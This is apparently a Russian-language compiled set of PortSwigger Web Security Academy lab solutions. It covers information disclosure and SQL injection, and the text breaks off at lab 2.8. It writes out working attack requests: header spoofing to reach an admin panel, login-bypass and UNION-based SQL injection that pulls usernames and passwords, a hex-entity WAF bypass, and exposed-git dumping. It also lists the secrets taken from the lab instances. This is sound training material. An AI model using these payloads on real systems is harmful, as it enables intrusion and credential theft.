# Все решения лабораторных PortSwigger Web Security Academy (Блоки 1-11)

Полный сводный документ по 109 уникальным лабораторным работам PortSwigger Web Security Academy (Блоки 1-11: `1.1`-`11.13`, 110 пунктов оглавления с учетом дубля `2.3`/`2.19` XML encoding).

- **Полнота охвата:** **11 из 11 блоков** (`1.1`-`11.13`, **109 уникальных лабораторных работ**).
- **Прогресс платформы (финальный контрольный уровень):** `35/64 Apprentice` + `66/175 Practitioner` + `8/40 Expert` = `109` закрытых лабораторных (`39%`).
- **Индекс тематических чатов с решениями:** [exported_chats/README.md](./exported_chats/README.md)
- **Полный каталог всех 31 тем и 273 лаб:** [PORTSWIGGER_ALL_273_LABS.md](./PORTSWIGGER_ALL_273_LABS.md)
- **Инструкция по структуре папки и скрипту проверки:** [README.md](./README.md)
- **Стартовый каркас проверок по темам:** [site_audit.py](./site_audit.py) + [audit_config.json](./audit_config.json)

---
# Блоки 1-3: Раскрытие информации, SQL-инъекции, внедрение команд ОС

Документ систематизирует все лабораторные работы PortSwigger Web Security Academy по Блокам 1-3 на основе отчетов (`report1`, `report3_paid`, `shpory`), скриншотов в `scratch/docx_media/`, экспортов чатов ([ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) в нарезке `part_1.md`, `part_2.md`, `part_3.md`; [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md); [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md); [ag_bbeca2be_sqli_cast_side_question.md](./exported_chats/ag_bbeca2be_sqli_cast_side_question.md); [artifact_portswigger_all_topics_and_labs.md](./exported_chats/artifact_portswigger_all_topics_and_labs.md); [codex_2026-11-29_01a2266d_missing_labs_audit.md](./exported_chats/codex_2026-11-29_01a2266d_missing_labs_audit.md)) и локальных скриптов в рабочей директории.

Везде ниже явно разделены:
- фактически наблюденные данные (зафиксированные в отчетах, скриншотах Burp Suite/браузера, переписке и локальных скриптах);
- справочные примечания по PortSwigger ([ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md), [artifact_portswigger_all_topics_and_labs.md](./exported_chats/artifact_portswigger_all_topics_and_labs.md)) в случаях, когда в отчете и на скриншоте отсутствует сам запрос или финальное значение.

---

## Сводка прогресса по дашбордам PortSwigger

Математическая сверка счетчиков на скриншотах дашборда PortSwigger подтверждает фактическое закрытие почти всех лабораторных Блоков 1-3 уже на этапе `report1`, включая работы без сохраненных скриншотов решения:

| Этап | Скриншот | Apprentice | Practitioner | Expert | Дельта и значение |
| :--- | :--- | :--- | :--- | :--- | :--- |
| Старт (`02.10.2026`) | `report1/image1.png` | `0/61` | `0/173` | `0/39` | Начало работы (0%). |
| После Блока 1 (`03.10.2026`) | `report1/image12.png` | `4/61` | `1/173` | `0/39` | Закрыты все 5/5 лаб Блока 1 (`1.1`-`1.4` Apprentice, `1.5` Practitioner). |
| После начала Блока 2 (`05.10.2026`) | `report1/image16.png` | `6/61` | `2/173` | `0/39` | +2 Apprentice (`2.1`, `2.2`) и +1 Practitioner (`SQL injection with filter bypass via XML encoding` в теле `2.3`). |
| Конец Блока 2 (`report1`) | `report1/image32.png` | `6/61` | `16/173` | `0/39` | +14 Practitioner по телу `2.4`-`2.18`. Из 18 лаб SQLi (2 App + 16 Prac) закрыты 17/18; не решена только 1 Practitioner (`Blind SQL injection with out-of-band data exfiltration`). |
| Конец `report1` (Блоки 1-5) | `report1/image58.png` | `10/61` | `28/173` | `1/39` | Блок 3 дал +1 Apprentice (`3.1`) и +3 Practitioner (`3.2`, `3.3`, `3.4`). Лаба `3.5` (Practitioner) осталась на дорешивание. |
| Дорешивание (`01-03.12.2026`) | `report3_paid/image24.png` -> `image33.png` | - | - | - | С триалом Burp Suite Professional закрыты обе платные лабы Блоков 1-3: `2.18` (тело `2.19` в `report1`) и `3.5`. |

---

## Блок 1. Information Disclosure (1.1 - 1.5)

Все 5 лабораторных работ Блока 1 решены в `report1` (02-03.10.2026). Текст и скриншоты `shpory` (`[p0]-[p72]`, `image1.png`-`image12.png`) полностью дублируют `report1` (хэши SHA256 файлов `shpory/image1.png`-`image16.png` побайтово совпадают с `report1/image1.png`-`image16.png`).

### 1.1 Раскрытие информации в сообщениях об ошибках

- **Официальное название PortSwigger:** `Information disclosure in error messages` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-error-messages`
- **Статус:** Решена в `report1` (`02.10.2026`)
- **Суть уязвимости и цель:** Параметр идентификатора товара принимает строку без валидации типа и возвращает подробный стектрейс исключения в HTTP 500. Цель - узнать номер версии стороннего фреймворка и отправить его через форму `Submit solution`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /product?productId=...` на стенде `0ad100b20318f2f08145666300cc002a.web-security-academy.net`.
  2. Наблюдение и запрос: при передаче нечисловой строки в браузере/запросе (на скриншоте `report1/image2.png` сервер обработал строку в неверной кодировке как `"ГђВ°"`) приложение вернуло статус `HTTP 500` и стектрейс `java.lang.NumberFormatException` для входной строки.
  3. Результат: в нижней части стектрейса (выделено на `report1/image2.png`) раскрыта версия фреймворка `Apache Struts 2 2.3.31`.
  4. Завершение (`part_1.md` `[0]-[5]`): через `Submit solution` отправлено значение `2 2.3.31` (изначальный ввод пользователя с префиксом `2 ` принят платформой; по формату PortSwigger требуется версия `2 2.3.31` / `2.3.31`). Статус - Solved.
- **Источники:** `report1` (`[p77]-[p85]`, `image2.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[0]-[5]`), `shpory`, [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md) (исходный запрос субагенту по 1.1-1.5), [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md).

### 1.2 Раскрытие информации на странице отладки

- **Официальное название PortSwigger:** `Information disclosure on debug page` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-on-debug-page`
- **Статус:** Решена в `report1` (`02.10.2026`)
- **Суть уязвимости и цель:** В исходном коде страницы оставлен HTML-комментарий со ссылкой на скрипт диагностики `phpinfo()`, где выводятся переменные окружения. Цель - извлечь `SECRET_KEY` и отправить его через `Submit solution`.
- **Решение и точный Payload:**
  1. Точка входа: главная страница `/` стенда `0a09002604485e3881957a8a009c006b.web-security-academy.net`.
  2. В DevTools (`report1/image3.png`) обнаружен HTML-комментарий:
     ```html
     <!-- <a href=/cgi-bin/phpinfo.php>Debug</a> -->
     ```
  3. Выполнен переход на `GET /cgi-bin/phpinfo.php` (`report1/image4.png`, версия PHP `7.4.3-4`).
  4. В разделе `Environment` зафиксированы переменные: `SECRET_KEY` = `bps3dtdyztsjyb7rjzsia5vm3xebw2h6`, `SESSION` = `QP6bBUF0MgaiX96PBeIzSC4pXvdViOmO`, `REMOTE_HOST` = `193.23.219.232`.
  5. Значение `bps3dtdyztsjyb7rjzsia5vm3xebw2h6` отправлено через `Submit solution`. Статус - Solved.
- **Источники:** `report1` (`[p86]-[p91]`, `image3.png`, `image4.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md`), `shpory`, [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md), [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md).

### 1.3 Раскрытие исходного кода через файлы резервных копий

- **Официальное название PortSwigger:** `Source code disclosure via backup files` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-via-backup-files`
- **Статус:** Решена в `report1` (`03.10.2026`)
- **Суть уязвимости и цель:** Скрытая директория с резервными копиями исходного кода доступна для листинга и чтения по HTTP. Цель - найти захардкоженный пароль базы данных и отправить его.
- **Решение и точный Payload:**
  1. На стенде `0a800068030a3df68081dfa8001300ee.web-security-academy.net` запрошен файл `GET /robots.txt`, где найдена строка `Disallow: /backup`.
  2. Запрос `GET /backup` вернул листинг директории с файлом `ProductTemplate.java.bak`.
  3. Запрос `GET /backup/ProductTemplate.java.bak` (`report1/image5.png`, `part_1.md` `[10]-[11]`) раскрыл исходный код класса `ProductTemplate` с захардкоженными учетными данными PostgreSQL в вызове `ConnectionBuilder.from(...)`: пароль `"0fiex12ikjnoevisnvmc2f6ty4k5p8o9"`.
  4. Найденный пароль отправлен через `Submit solution`. Статус - Solved.
- **Источники:** `report1` (`[p92]-[p97]`, `image5.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[10]-[11]`), `shpory`, [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md), [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md).

### 1.4 Обход аутентификации через раскрытие информации

- **Официальное название PortSwigger:** `Authentication bypass via information disclosure` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-authentication-bypass`
- **Статус:** Решена в `report1` (`03.10.2026`)
- **Суть уязвимости и цель:** Поддержка HTTP-метода `TRACE` позволяет увидеть внутренний заголовок, который добавляет фронтенд-прокси, и подделать IP-адрес клиента для доступа к админ-панели. Цель - зайти в `/admin` и удалить пользователя `carlos`.
- **Примечание по сложности:** В `part_1.md` (`[12]`) и каталоге PortSwigger (`artifact_portswigger_all_topics_and_labs.md`) эта лабораторная имеет уровень `APPRENTICE` (в справочнике `ag_3d5f5385_info_disclosure_guide.md` на строке 120 ошибочно указано `PRACTITIONER`, счетчик `report1/image12.png` показывает 4 Apprentice + 1 Practitioner по итогам Блока 1).
- **Решение и точный Payload:**
  1. На первом инстансе `0a9200260328a97484e4db0400e000bb.web-security-academy.net` отправлен запрос `TRACE /admin HTTP/2` (`report1/image6.png`, `part_1.md` `[16]-[18]`). В ответе отразился добавленный прокси заголовок `X-Custom-IP-Authorization: 193.23.219.232`.
  2. Отправлен запрос с подменой заголовка на локальный адрес:
     ```http
     GET /admin HTTP/2
     X-Custom-IP-Authorization: 127.0.0.1
     ```
     Сервер открыл панель администратора со ссылкой удаления `/admin/delete?username=carlos` (`report1/image7.png`).
  3. Инстанс истек по таймауту, поэтому удаление выполнено на перезапущенном стенде `0a2c00d904acd6eb8184bc06008c0034.web-security-academy.net`:
     ```http
     GET /admin/delete?username=carlos HTTP/2
     Host: 0a2c00d904acd6eb8184bc06008c0034.web-security-academy.net
     X-Custom-IP-Authorization: 127.0.0.1
     ```
  4. Наблюдаемый результат: ответ `HTTP/2 302 Found` с `Location: /admin` (`report1/image8.png`) и баннер `LAB Solved` (`report1/image9.png`).
- **Источники:** `report1` (`[p98]-[p108]`, `image6.png`, `image7.png`, `image8.png`, `image9.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[12]-[18]`), `shpory`, [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md), [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md).

### 1.5 Раскрытие информации в истории системы контроля версий Git

- **Официальное название PortSwigger:** `Information disclosure in version control history` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history`
- **Статус:** Решена в `report1` (`03.10.2026`)
- **Суть уязвимости и цель:** Каталог `/.git/` открыт для внешнего скачивания, а в более раннем коммите хранился пароль администратора, удаленный в последнем коммите. Цель - вытащить пароль из истории Git, войти как `administrator` и удалить `carlos`.
- **Решение и точный Payload:**
  1. Проверка `GET /.git/` показала открытый листинг директории (`report1/image10.png` фиксирует `Index of /.git/objects/99` с объектом `d9d77074cc6a9130f6eeaf8809dd1e6d54212b`).
  2. В `report1` (`[p110]-[p126]`) описан разбор `.git/logs/HEAD` и распаковка сжатого Git-блоба через Python:
     ```bash
     python -c "import zlib; print(zlib.decompress(open('b43cbf9163443c3e1e4dbf6cb1944ab05aa6bf', 'rb').read()).decode('latin1'))"
     ```
     Наблюдаемый вывод: `blob 36ADMIN_PASSWORD=gfyyc7d1hm8u8lztwv1n`.
  3. Дополнительно репозиторий со стенда `0a2600ba0325789b808c677500fe007c.web-security-academy.net` был выгружен локально скриптом dump_git.py (создан `2026-10-03T12:50:46Z`, запущен `12:56:50Z..12:56:53Z` в логе `252c7dc1`) в каталог lab_repo/. Просмотр `git log -p` в `lab_repo/` показывает два коммита:
     - Первый коммит `99d9d77074cc6a9130f6eeaf8809dd1e6d54212b` (`Add skeleton admin panel`): файл `admin.conf` содержал `ADMIN_PASSWORD=gfyyc7d1hm8u8lztwv1n`, а `admin_panel.php` - заглушку `<?php echo 'TODO: build an amazing admin panel, but remember to check the password!'; ?>`.
     - Второй коммит `ac4454f4ae1f1ff3aab5180d631afaf18c0d453a` (`Remove admin password from config`): строка изменена с `-ADMIN_PASSWORD=gfyyc7d1hm8u8lztwv1n` на `+ADMIN_PASSWORD=env('ADMIN_PASSWORD')`.
  4. Выполнен вход под `administrator` с паролем `gfyyc7d1hm8u8lztwv1n` и удален пользователь `carlos` (`report1/image11.png` - `LAB Solved`).
- **Источники:** `report1` (`[p109]-[p130]`, `image10.png`, `image11.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md`), dump_git.py, lab_repo/, `shpory`, [ag_9f09e0fe_info_disclosure_writeups.md](./exported_chats/ag_9f09e0fe_info_disclosure_writeups.md), [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md).

---

## Блок 2. SQL Injection (2.1 - 2.19 в оглавлении `report1`, 18 уникальных лаб PortSwigger)

### Разъяснение смещения нумерации (`report1` TOC vs Body vs `report3_paid` vs PortSwigger)

В официальном курсе PortSwigger в разделе SQL Injection ровно 18 лабораторных работ (2 `APPRENTICE`, 16 `PRACTITIONER`). В оглавлении `report1` (сгенерированном в `part_2.md` `[263]-[264]` от `16.10.2026`) оказалось 19 пунктов (`2.1`-`2.19`), так как лабораторная `SQL injection with filter bypass via XML encoding` попала в оглавление дважды (как `2.3` и как `2.19`). При этом в основном теле `report1` лабы шли в порядке фактического прохождения на сайте, поэтому номера в теле документа съехали относительно оглавления начиная с `2.3`, а платная `Blind SQL injection with out-of-band data exfiltration` в `report1` попала под номер `2.19` тела и затем была перенесена в `report3_paid` под правильный номер `2.18`.

Полная таблица сопоставления:

| Номер в TOC `report1` | Заголовок в TOC `report1` | Номер в теле `report1` | Скриншот в `report1` / `report3_paid` | Реальная лаба PortSwigger | Итоговый статус |
| :--- | :--- | :--- | :--- | :--- | :--- |
| `2.1` | `SQL-инъекция в предложении WHERE для получения скрытых данных` | `2.1` | `report1/image13.png` | `SQL injection vulnerability in WHERE clause allowing retrieval of hidden data` | Решена в `report1` |
| `2.2` | `SQL-инъекция для обхода проверки подлинности` | `2.2` | `report1/image14.png` | `SQL injection vulnerability allowing login bypass` | Решена в `report1` |
| `2.3` | `SQL-инъекция с обходом фильтрации через XML-кодирование` | `2.3` | `report1/image15.png` | `SQL injection with filter bypass via XML encoding` | Решена в `report1` (в теле `2.3`) |
| `2.4` | `SQL-инъекция UNION, определение количества возвращаемых столбцов` | `2.4`, `2.5` | `report1/image17.png`, `image18.png` | `SQL injection UNION attack, determining the number of columns returned by the query` | Решена в `report1` (в теле `2.4`-`2.5`) |
| `2.5` | `SQL-инъекция UNION, поиск столбца с текстовыми данными` | `2.10` | `report1/image25.png` | `SQL injection UNION attack, finding a column containing text` | Решена в `report1` (в теле `2.10`; подтверждено `image32.png`) |
| `2.6` | `SQL-инъекция UNION, получение нескольких значений в одном столбце` | `2.12` | `report1/image27.png` | `SQL injection UNION attack, retrieving multiple values in a single column` | Решена в `report1` (в теле `2.12`) |
| `2.7` | `SQL-инъекция UNION, извлечение данных из других таблиц базы` | `2.11` | `report1/image26.png` | `SQL injection UNION attack, retrieving data from other tables` | Решена в `report1` (в теле `2.11`) |
| `2.8` | `Определение типа и версии базы данных (Oracle)` | `2.6` | `report1/image19.png` | `SQL injection attack, querying the database type and version on Oracle` | Решена в `report1` (в теле `2.6`) |
| `2.9` | `Определение типа и версии базы данных (MySQL и Microsoft)` | `2.7` | `report1/image20.png` | `SQL injection attack, querying the database type and version on MySQL and Microsoft` | Решена в `report1` (в теле `2.7`) |
| `2.10` | `Листинг содержимого базы данных (СУБД отличные от Oracle)` | `2.8` | `report1/image21.png`, `image22.png` | `SQL injection attack, listing the database contents on non-Oracle databases` | Решена в `report1` (в теле `2.8`) |
| `2.11` | `Листинг содержимого базы данных (Oracle)` | `2.9` | `report1/image23.png`, `image24.png` | `SQL injection attack, listing the database contents on Oracle` | Решена в `report1` (в теле `2.9`) |
| `2.12` | `Слепая SQL-инъекция с условными ответами приложения` | `2.13` | `report1/image28.png`, `image29.png` | `Blind SQL injection with conditional responses` | Решена в `report1` (в теле `2.13`, `solve_blind.py`) |
| `2.13` | `Слепая SQL-инъекция с вызовом условных ошибок базы` | `2.14` | `report1/image30.png` | `Blind SQL injection with conditional errors` | Решена в `report1` (в теле `2.14`, `solve_oracle_blind.py`) |
| `2.14` | `SQL-инъекция с явным выводом ошибок базы данных` | `2.15` | Нет скриншота | `Visible error-based SQL injection` | Решена в `report1` (в теле `2.15`; подтверждено `part_1.md` + `image32.png`) |
| `2.15` | `Слепая SQL-инъекция с задержкой по времени` | `2.16` | `report1/image31.png` | `Blind SQL injection with time delays` | Решена в `report1` (в теле `2.16`) |
| `2.16` | `Слепая SQL-инъекция с задержкой по времени и извлечением данных` | `2.17` | Нет скриншота | `Blind SQL injection with time delays and information retrieval` | Решена в `report1` (в теле `2.17`; подтверждено `image32.png`) |
| `2.17` | `Слепая SQL-инъекция с внеполосным сетевым взаимодействием` | `2.18` | Нет скриншота | `Blind SQL injection with out-of-band interaction` | Решена в `report1` (в теле `2.18`; подтверждено `part_1.md` + `image32.png`) |
| `2.18` | `Слепая SQL-инъекция с внеполосной утечкой данных` | `2.19` | `report1/image32.png`, `report3_paid/image25.png` | `Blind SQL injection with out-of-band data exfiltration` | Пропущена в `report1` ("Это слишком платно"), дорешана в `report3_paid` под номером `2.18` |
| `2.19` | `Обход фильтров SQL-инъекции через XML-кодирование сущностей` | - | - | Дубль `2.3` (`SQL injection with filter bypass via XML encoding`) | Дубль в оглавлении `report1` |

Ниже описания `2.1`-`2.19` приведены в строгом порядке пунктов оглавления `report1` с явным указанием номера в теле `report1`.

---

### 2.1 SQL-инъекция в предложении WHERE для получения скрытых данных

- **Положение в `report1`:** TOC `2.1` / тело `2.1` (`shpory` также содержит дубль до `2.3`)
- **Официальное название PortSwigger:** `SQL injection vulnerability in WHERE clause allowing retrieval of hidden data` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data`
- **Статус:** Решена в `report1` (`05.10.2026`)
- **Суть уязвимости и цель:** Параметр категории в SQL-запросе `WHERE category = '...' AND released = 1` подставляется без экранирования. Цель - закрыть строковый литерал и обойти фильтр `released = 1`, чтобы вывести скрытые товары.
- **Решение и точный Payload:**
  1. На стенде `0a3a0021038f4c428058eaf900ef00f2.web-security-academy.net` изначально по ошибке проверялся `/product?productId=12` (`part_1.md` `[31]-[34]`), затем выбрана корректная точка входа фильтрации категорий `GET /filter?category=...`.
  2. Отправлен запрос:
     ```http
     GET /filter?category='+OR+1=1-- HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image13.png`): условие `OR 1=1` с закомментированным остатком запроса вернуло неопубликованные товары (включая `No Doubt`, `Giant Robot` и др.), баннер `LAB Solved`.
- **Источники:** `report1` (`[p134]-[p136]`, `image13.png`), `part_1.md` (`[31]-[34]`), `shpory`.

### 2.2 SQL-инъекция для обхода проверки подлинности

- **Положение в `report1`:** TOC `2.2` / тело `2.2`
- **Официальное название PortSwigger:** `SQL injection vulnerability allowing login bypass` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/sql-injection/lab-login-bypass`
- **Статус:** Решена в `report1` (`05.10.2026`)
- **Суть уязвимости и цель:** Значение поля `username` на форме логина напрямую конкатенируется в SQL-запрос проверки учетных данных. Цель - закомментировать проверку пароля и войти под учетной записью `administrator`.
- **Решение и точный Payload:**
  1. Точка входа: форма входа `POST /login` (стенд `0a010027030785b0804e682500eb00b2.web-security-academy.net`).
  2. После первых неудачных попыток в Burp (сбившаяся кодировка/кириллические символы в `part_1.md` `[39]-[40]`) payload передан напрямую в поле логина:
     ```text
     username: administrator'--
     password: <любое значение>
     ```
  3. Наблюдаемый результат (`report1/image14.png`): вход выполнен под администратором (`Your username is: administrator`), баннер `LAB Solved`.
- **Источники:** `report1` (`[p137]-[p141]`, `image14.png`), `part_1.md` (`[39]-[40]`), `shpory`.

### 2.3 SQL-инъекция с обходом фильтрации через XML-кодирование

- **Положение в `report1`:** TOC `2.3` (дублировано в TOC как `2.19`) / тело `2.3`
- **Официальное название PortSwigger:** `SQL injection with filter bypass via XML encoding` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding`
- **Статус:** Решена в `report1` (`05.10.2026`)
- **Суть уязвимости и цель:** Параметр `storeId` в XML-запросе проверки остатков передается в SQL-запрос, но WAF блокирует открытые ключевые слова вроде `UNION` и `SELECT`. Цель - обойти фильтр с помощью XML-сущностей (hex-entities), вытащить логин и пароль из `users` и войти как `administrator`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock` на стенде `0a6a00e4033aa61381b35eca002e0054.web-security-academy.net`. В черновых заметках `part_1.md` (`[41]-[42]`) сначала проверялось арифметическое выражение (`1+2` в записях пользователя / `1+1` по методике PortSwigger), подтвердившее вычисление внутри SQL, при этом прямой `UNION SELECT` блокировался WAF.
  2. Тело XML-запроса закодировано в XML hex-сущности (`&#x...;`, эквивалент строки `1 UNION SELECT username || '~' || password FROM users`):
     ```xml
     <?xml version="1.0" encoding="UTF-8"?>
     <stockCheck>
       <productId>1</productId>
       <storeId>&#x31;&#x20;&#x55;&#x4e;&#x49;&#x4f;&#x4e;&#x20;&#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;&#x20;&#x75;&#x73;&#x65;&#x72;&#x6e;&#x61;&#x6d;&#x65;&#x20;&#x7c;&#x7c;&#x20;&#x27;&#x7e;&#x27;&#x20;&#x7c;&#x7c;&#x20;&#x70;&#x61;&#x73;&#x73;&#x77;&#x6f;&#x72;&#x64;&#x20;&#x46;&#x52;&#x4f;&#x4d;&#x20;&#x75;&#x73;&#x65;&#x72;&#x73;</storeId>
     </stockCheck>
     ```
     (В `report1` `[p143]` и `part_1.md` `[41]-[42]` указано использование кодирования через XML hex entities / Hackvertor `<@hex_entities>`).
  3. Парсер XML декодировал сущности уже после прохождения WAF, ответ вернул учетные данные пользователей, включая `administrator`.
  4. Выполнен вход под `administrator`. Наблюдаемый результат (`report1/image15.png`): `Your username is: administrator`, баннер `LAB Solved`; дашборд `report1/image16.png` подтверждает закрытие 2-й Practitioner-лабы (итого `6/61 Apprentice`, `2/173 Practitioner`).
- **Источники:** `report1` (`[p142]-[p146]`, `image15.png`, `image16.png`), `part_1.md` (`[41]-[42]`), `shpory` (до `2.3`), `ag_3d5f5385_info_disclosure_guide.md`.

### 2.4 SQL-инъекция UNION, определение количества возвращаемых столбцов

- **Положение в `report1`:** TOC `2.4` / тело `2.4` и `2.5` (разнесено в тексте отчета на два пункта с двумя инстансами)
- **Официальное название PortSwigger:** `SQL injection UNION attack, determining the number of columns returned by the query` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Фильтр категорий уязвим к `UNION`-инъекции. Цель - определить точное число столбцов исходного `SELECT`-запроса с помощью последовательности `NULL`.
- **Решение и точный Payload:**
  1. На инстансе `0ad1008e04535acc805f08e7009d0052.web-security-academy.net` (тело `2.4`, `report1/image17.png`) в HTTP History видны запросы к `/filter?category=%27+UNION+SELE...` с ответами `500` при несовпадении числа столбцов.
  2. На инстансе `0a6f00f40470277a8206cae5009f0048.web-security-academy.net` (тело `2.5`, `report1/image18.png`) подобран рабочий запрос с тремя `NULL`:
     ```http
     GET /filter?category='+UNION+SELECT+NULL,NULL,NULL-- HTTP/2
     ```
     (Примечание: в тексте `report1` `[p152]` допущена опечатка `/filter?category=%27+UNION+NULL,NULL,NULL--` с пропущенным `SELECT`, но сам скриншот `report1/image18.png` четко показывает выполненный в адресной строке браузера payload `' UNION SELECT NULL,NULL,NULL--`).
  3. Наблюдаемый результат (`report1/image18.png`): страница вернула `HTTP 200` без ошибки БД, баннер `LAB Solved`.
- **Источники:** `report1` (`[p147]-[p154]`, `image17.png`, `image18.png`), `part_1.md`.

### 2.5 SQL-инъекция UNION, поиск столбца с текстовыми данными

- **Положение в `report1`:** TOC `2.5` / тело `2.10`
- **Официальное название PortSwigger:** `SQL injection UNION attack, finding a column containing text` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** После определения числа столбцов (3) нужно выяснить, какой из них совместим со строковым типом данных, и вывести случайную строку из условия задания.
- **Решение и точный Payload:**
  1. Точка входа: `GET /filter?category=...`.
  2. На скриншоте `report1/image25.png` (под заголовком `2.10` в теле `report1`) зафиксирована проверка совместимости типов во всех трех позициях:
     ```http
     GET /filter?category='+UNION+SELECT+'1','fd','1'-- HTTP/2
     ```
     На странице отобразилась строка таблицы товаров со значением `fd` (во 2-м столбце) и ценой `$0.01`, подтверждающая текстовый тип столбца.
  3. Согласно `part_1.md` (`[53]-[54]`), для завершения лабы требовалось подставить случайную целевую строку `<TARGET>` из желтого баннера PortSwigger во 2-й столбец:
     ```http
     GET /filter?category='+UNION+SELECT+NULL,'<TARGET>',NULL-- HTTP/2
     ```
  4. Фактическое решение подтверждается финальным счетчиком дашборда `report1/image32.png` (`16/173 Practitioner`: в Блоке 2 закрыты все 15 остальных Practitioner-лаб, кроме платной `2.18`).
- **Источники:** `report1` (`[p174]-[p178]`, `image25.png`, `image32.png`), `part_1.md` (`[53]-[54]`), `ag_3d5f5385_info_disclosure_guide.md`.

### 2.6 SQL-инъекция UNION, получение нескольких значений в одном столбце

- **Положение в `report1`:** TOC `2.6` / тело `2.12`
- **Официальное название PortSwigger:** `SQL injection UNION attack, retrieving multiple values in a single column` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Запрос возвращает только один текстовый столбец, из-за чего логин и пароль нужно склеить оператором конкатенации в одно поле. Цель - получить пароль `administrator` из таблицы `users` и войти.
- **Решение и точный Payload:**
  1. Точка входа: `GET /filter?category=...` (`report1/image27.png`, `part_1.md` `[55]-[56]`).
  2. Отправлен запрос с конкатенацией `||` во 2-м столбце:
     ```http
     GET /filter?category='+UNION+SELECT+NULL,username||'~'||password+FROM+users-- HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image27.png`): в выдаче появились строки `administrator~l6wgjr2gqadrgy3mk4b9` и `wiener~rgcu75nv4ubzc68324k7`.
  4. Выполнен вход под `administrator` с паролем `l6wgjr2gqadrgy3mk4b9`. Статус - Solved (подтверждено счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p182]-[p186]`, `image27.png`, `image32.png`), `part_1.md` (`[55]-[56]`).

### 2.7 SQL-инъекция UNION, извлечение данных из других таблиц базы

- **Положение в `report1`:** TOC `2.7` / тело `2.11`
- **Официальное название PortSwigger:** `SQL injection UNION attack, retrieving data from other tables` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Два возвращаемых столбца принимают текст, а в БД существует таблица `users` со столбцами `username` и `password`. Цель - извлечь учетные данные через `UNION SELECT` и войти как `administrator`.
- **Решение и точный Payload:**
  1. В отчете `report1` (`[p181]`) под заголовком `2.11` указано, что лабораторная решена сразу по описанию на PortSwigger (`"Решение блин прямо в тексте обьяснения буквально"`), без запросов в чате `part_1.md`.
  2. Справочный payload PortSwigger (`ag_3d5f5385_info_disclosure_guide.md`): `GET /filter?category='+UNION+SELECT+username,+password+FROM+users--` (точный текст HTTP-запроса и пароль не зафиксированы ни в тексте отчета, ни на скриншоте).
  3. Фактически наблюденный результат (`report1/image26.png`, стенд `0a04000e04da178e8088673200690040.web-security-academy.net`): выполнен вход в аккаунт `administrator` (`Your username is: administrator`), баннер `LAB Solved`.
- **Источники:** `report1` (`[p179]-[p181]`, `image26.png`), `ag_3d5f5385_info_disclosure_guide.md`.

### 2.8 Определение типа и версии базы данных (Oracle)

- **Положение в `report1`:** TOC `2.8` / тело `2.6`
- **Официальное название PortSwigger:** `SQL injection attack, querying the database type and version on Oracle` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** В Oracle каждый `SELECT` требует конструкцию `FROM`, а версия сервера хранится в системном представлении `v$version`. Цель - вывести баннер версии базы данных.
- **Решение и точный Payload:**
